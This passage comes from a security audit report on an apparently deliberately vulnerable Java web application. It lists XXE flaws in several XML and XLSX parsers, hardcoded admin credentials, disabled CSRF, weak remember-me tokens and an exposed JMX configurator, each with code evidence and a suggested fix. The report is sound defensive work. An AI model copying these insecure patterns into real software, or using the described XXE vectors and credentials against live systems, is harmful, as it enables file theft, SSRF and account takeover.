- **Explanation**: XMLReader obtained from a default SAXParserFactory with no hardening features set; attacker-controlled XML resolves external entities, enabling file read and SSRF.

### [HIGH] XXE via `DocumentHelper.parseText` in `/xxe/DocumentHelper/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: dom4j `DocumentHelper.parseText` on attacker input with older dom4j versions (< 2.1.1) resolves external entities, allowing local file disclosure and SSRF (as noted in the code comment, fixed only by upgrading dom4j).

### [HIGH] XXE via XML Beam projection in `/xxe/xmlbeam/vuln` (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:420-427`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: Spring Data's `ProjectedPayload` with XML Beam uses a vulnerable XMLBeam version (CVE-2018-1259) that processes external entities when unmarshalling the request body. An attacker posts crafted XML with a DOCTYPE/external entity; the resolved content ends up in `user.getUserName()` which is echoed in the response, giving direct arbitrary file read and SSRF against internal services.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via malicious XLSX upload (Apache POI OOXML parsing)
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint parses an attacker-supplied XLSX file with `XSSFWorkbook`. With vulnerable POI versions (≤3.10), the underlying XML parser does not disable external entities. An attacker uploads a crafted XLSX containing a DTD with an external entity (e.g., in `[Content_Types].xml`), causing the server to fetch attacker-controlled URLs (SSRF/internal network probing) or read local files, which can be exfiltrated via out-of-band channels or reflected in cell values returned in the response body. Fix: use POI 3.15+ or explicitly disable DTDs/external entities in the XML parser.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via malicious xlsx upload in xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint parses a user-supplied xlsx file with xlsx-streamer (< 2.1.0), which processes the embedded XML parts (e.g., `xl/workbook.xml`) without disabling external entities. An attacker uploads a crafted xlsx containing an XXE payload (external entity or file:// DOCTYPE) to read arbitrary files from the server or perform SSRF via the parser's outbound requests. Fix: upgrade xlsx-streamer to ≥ 2.1.0 or configure the underlying XML parser to disallow DTDs/external entities.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and passwords are hardcoded in source in plaintext with no `PasswordEncoder`. Anyone with access to the source or repository artifacts obtains valid `USER`/`ADMIN` credentials, and the trivially guessable passwords allow direct login and access to `anyRequest().authenticated()` endpoints. Passwords should be BCrypt-hashed and externalized from source.

### [HIGH] CSRF protection disabled by default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The `csrfRequestMatcher` returns `false` (never requires CSRF token) unless `joychou.security.csrf.enabled` is explicitly set to `true`. With CSRF effectively disabled, an attacker can craft a malicious page that triggers authenticated state-changing POST requests (session or rememberMe cookie is sent automatically), e.g. admin actions, on behalf of a logged-in user.

### [MEDIUM] Remember-me sessions without token signature key / persistent session risk
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:86`
- **CWE**: CWE-613
- **Evidence**:
```java
.rememberMe();
```
- **Explanation**: Default `rememberMe()` uses a hash-based token derived from the (hardcoded, weak) user password; combined with the plaintext credentials above, an attacker who knows a user's password can forge remember-me tokens offline. Given the hardcoded weak passwords, remember-me tokens become predictable, undermining session security. Use a random, externalized key (`key(...)`) and hashed passwords.

## src/main/resources/logback-online.xml

### [LOW] Insecure JMX configurator exposes log management MBean
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers a Logback JMX MBean on the platform MBean server, allowing remote modification of logger levels and reloading of the logging configuration via JMX. If the JVM's JMX agent is enabled remotely (e.g., `-Dcom.sun.management.jmxremote.port=...`) without authentication/SSL, an attacker can alter logging (suppress audit logs) or reload a malicious config, weakening logging/monitoring controls. Unless JMX access is explicitly needed for operations, this line should be removed or JMX must be secured with authentication and TLS.
